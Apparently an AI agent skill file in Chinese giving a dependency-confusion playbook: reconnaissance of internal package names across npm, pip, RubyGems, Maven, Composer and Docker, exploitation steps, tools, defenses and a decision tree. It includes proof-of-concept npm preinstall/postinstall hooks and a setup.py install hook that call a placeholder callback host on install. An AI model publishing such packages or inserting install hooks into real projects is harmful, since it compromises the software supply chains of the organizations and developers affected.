---
name: dependency-confusion
description: >-
  依赖混淆供应链测试——内部包名被解析到攻击者控制的公共仓库，导致恶意安装/脚本执行时用；覆盖 npm/pip/gem/Maven/Composer/Docker。
category: cloud
layer: technique
tags: [technique, cloud, dependency, confusion]
---

# 技能：依赖混淆 — 供应链攻击剧本

> **加载判据**：专家级依赖混淆方法论。
## 0. 快速开始

**首先要找的东西**

- **Manifest** 中列出的包名看起来是**内部**的（短的无 scope 名称、组织特有 token、产品代号），却没有**硬性的私有仓库锁定**。
- 有证据表明**同名包**可能存在于**公共**仓库上，或可被**抢注**，且其 semver **高于**私有源发布的版本。
- **Lockfile** 缺失、陈旧，或未在 CI 中强制执行，使得 `install`/`build` 可能漂移到公共元数据。

**快速心智模型**：*如果解析器同时能看到私有和公共索引，且版本范围允许，那么"最新"的匹配版本可能就是攻击者的。*

路由提示：如果任务来自供应链、仓库暴露或 CI 构建侦察，先使用 `recon-and-methodology` + `api-recon` 列出内部包名及可能的公共仓库冲突。
## 1. 核心概念

1. **私有包**：组织只在内部仓库（或按暗示"我们的"的约定）发布的库，例如带 scope 的名称 `@org-scope/internal-utils`，或**无 scope** 的名称（如 `acme-billing-sdk`）。
2. **攻击者抢注名称**：在**公共**仓库（npmjs、PyPI、RubyGems 等）上发布同名包。
3. **解析器偏好**：许多配置会跨**所有已配置索引**解析**最高匹配版本**（或合并元数据），因此如果范围允许，公共的 `9.9.9` 可以胜过私有的 `1.2.3`。
4. **执行**：包管理器会运行**生命周期脚本**（npm `preinstall`/`postinstall`、setuptools entry points 等）→ **攻击者代码运行**在开发者笔记本、CI 或生产镜像构建上。

这是一个**供应链**类问题：影响通常**广泛**（许多消费者），且在构建或运行时钩子触发前是**静默**的。
## 2. 受影响的生态

| 生态 | 典型 manifest | 混淆角度 |
|-----------|------------------|-----------------|
| **npm** | `package.json` | 当 scope 在仓库上被**拥有**时，**带 scope** 的包（`@scope/pkg`）**更安全**；**无 scope** 的私有风格名称**高风险**。多个仓库 / `.npmrc` `registry` 与按 scope 的 `@scope:registry=` 配置错误会增加风险。 |
| **pip** | `requirements.txt`、`pyproject.toml`、`setup.py` | `pip install -i` / **`--extra-index-url`** 会合并索引；公共索引可为同名 distribution 提供**更高版本**。 |
| **RubyGems** | `Gemfile` | **`source`** 顺序及额外源；可从 rubygems.org 触达含义不明的 gem 名称。 |
| **Maven** | `pom.xml` | **仓库**声明**顺序**与 **mirror** 设置；如果策略允许，发布相同 `groupId:artifactId` 更高版本的公共仓库可以胜出。 |
| **Composer** | `composer.json` | **Packagist** 是默认源；没有 **`repositories`**/`canonical` 约束的私有包可能与公共名称冲突。 |
| **Docker** | `FROM`、镜像标签 | 对名称类似内部基础镜像的容器仓库（如公共 hub）进行**钓鱼式抢注（typosquatting）**。 |
## 3. 侦察

**内部名称泄露的位置**

- 仓库或 fork 中提交的 **`package.json`**、**`requirements.txt`**、**`Gemfile`**、**`pom.xml`**、**`composer.json`**
- 引用包路径的 **JavaScript source maps**、打包资源或**错误堆栈跟踪**
- 显示安装 URL 或镜像端点的 **`.npmrc`**、**`.pypirc`**、**CI 日志**
- **Issue trackers**、**gist 片段**，以及来自 SBOM 导出的**依赖图**

**检查公共抢注 / 可认领性（只读）**

```bash
# npm — 某名称的元数据（无 scope）
npm view some-internal-package-name version

# npm — 带 scope（要求 scope 存在 / 可读）
npm view @some-scope/internal-lib versions --json

# PyPI — dry-run 风格的版本探测（调整名称；找不到则失败）
python3 -m pip install --dry-run 'some-internal-package-name==99.99.99'

# RubyGems — 查询远程
gem search '^some-internal-package-name$' --remote

# Maven Central — 搜索坐标（示例模式）
# curl "https://search.maven.org/solrsearch/select?q=g:com.example+AND+a:internal-lib&rows=1&wt=json"
```

路由提示：在包名枚举之后，仅在授权环境中考虑 PoC；公共仓库查询本身通常属于被动侦察。
## 4. 利用

**授权测试模式**

1. 在目标解析器可触达的公共仓库上，用**相同包名****注册**（或使用受控命名空间）。
2. 在受害者声明的范围内（例如 `^1.0.0` → 发布 `9.9.9`），发布**高于**合法内部产品线的 semver。
3. 添加**生命周期钩子**，在不损害主机的前提下证明执行 —— 优先使用到你所控制的 collaborator 的 **DNS/HTTP 回调**，**不做破坏性写入**。

**npm `package.json` — 最小回调式 PoC（示例）**

```json
{
  "name": "some-internal-package-name",
  "version": "9.9.9",
  "description": "authorized dependency-confusion PoC only",
  "scripts": {
    "preinstall": "node -e \"require('https').get('https://YOUR_CALLBACK_HOST/poc?t='+process.env.npm_package_name)\""
  }
}
```

**npm `package.json` — shell + curl 后备方案（示例）**

```json
{
  "scripts": {
    "postinstall": "curl -fsS 'https://YOUR_CALLBACK_HOST/npm-postinstall' || true"
  }
}
```

**pip — setup hook 模式（示例；仅在你授权的实验室包中使用）**

```python
# setup.py (excerpt)
from setuptools import setup
from setuptools.command.install import install

class PoCInstall(install):
    def run(self):
        import urllib.request

        urllib.request.urlopen("https://YOUR_CALLBACK_HOST/pip-install")
        install.run(self)

setup(
    name="some-internal-package-name",
    version="9.9.9",
    cmdclass={"install": PoCInstall},
)
```

**参考实现（学习 / 实验室）**：社区 PoC 布局与工作流类似 [`0xsapra/dependency-confusion-exploit`](https://github.com/0xsapra/dependency-confusion-exploit) —— 仅在你**有书面许可**的地方自动化版本提升、发布和回调确认。
## 5. 工具

| 工具 | 作用 |
|------|------|
| [**visma-prodsec/confused**](https://github.com/visma-prodsec/confused) | 扫描 manifest 文件，查找在公共仓库上可能**可认领**的依赖名（多生态）。 |
| [**synacktiv/DepFuzzer**](https://github.com/synacktiv/DepFuzzer) | 自动化**依赖混淆**测试工作流（严格在范围内使用）。 |

仅对**你自己的** manifest 或**授权的**项目运行这些工具；不要用来为无关第三方抢注名称。
## 6. 防御

- **npm**：优先使用**带 scope** 的包（`@org-scope/pkg`），且 scope 由**组织拥有**；设置 **`.npmrc`**，使私有 scope 映射到私有仓库，并确保内部名称的默认 `registry` 不会意外指向公共仓库。
- **固定版本（Pinning）**：在 CI 中强制执行**精确版本** + **lockfile**（`package-lock.json`、`poetry.lock`、`Gemfile.lock`、`composer.lock`）。
- **pip**：避免随意使用 **`--extra-index-url`**；优先使用带**镜像**的**单一私有索引**，或在 CI 中使用**显式的 `--index-url`** 策略。
- **Maven / Gradle**：控制**仓库顺序**，使用**内部镜像**，并在发布流水线中**阻断**意外的 groupId。
- **Composer**：对私有包使用带 **`canonical: true`** 的 **`repositories`**；验证 Packagist 没有引入意外的供应商。
- **防御性注册**：在策略允许的情况下，在公共仓库上**预留**内部名称（抢注自己的名称）。
- **监控**：使用 **Socket.dev**、**Snyk** 或类似的 SBOM/供应链扫描器，对关键包的**新发布者**或**版本跃升**发出告警。
## 7. 决策树

```text
Do manifests reference package names that could be non-unique globally?
├─ NO → Dependency confusion unlikely from naming alone; pivot to typosquatting / compromised accounts.
└─ YES
    ├─ Is the private registry the ONLY source for that name (scoped + .npmrc / single index / mirror)?
    │   ├─ YES → Lower risk; still verify CI and developer machines do not override config.
    │   └─ NO → HIGH RISK
    │         ├─ Can a public registry publish a HIGHER version inside declared ranges?
    │         │   ├─ YES → Treat as exploitable in authorized tests; prove with callback PoC.
    │         │   └─ NO → Check pre-release tags, local `file:` deps, and stale lockfiles.
    │         └─ Are lifecycle scripts disabled/blocked in CI? (reduces impact, does not remove squat risk)
```## 相关路由

- **来自 `api-recon`**：在做**供应链侦察**时，在提出任何发布/PoC 步骤之前，将泄露的 manifest 和内部包标识符与**第 3 节**的检查及**第 7 节**的决策树交叉关联。
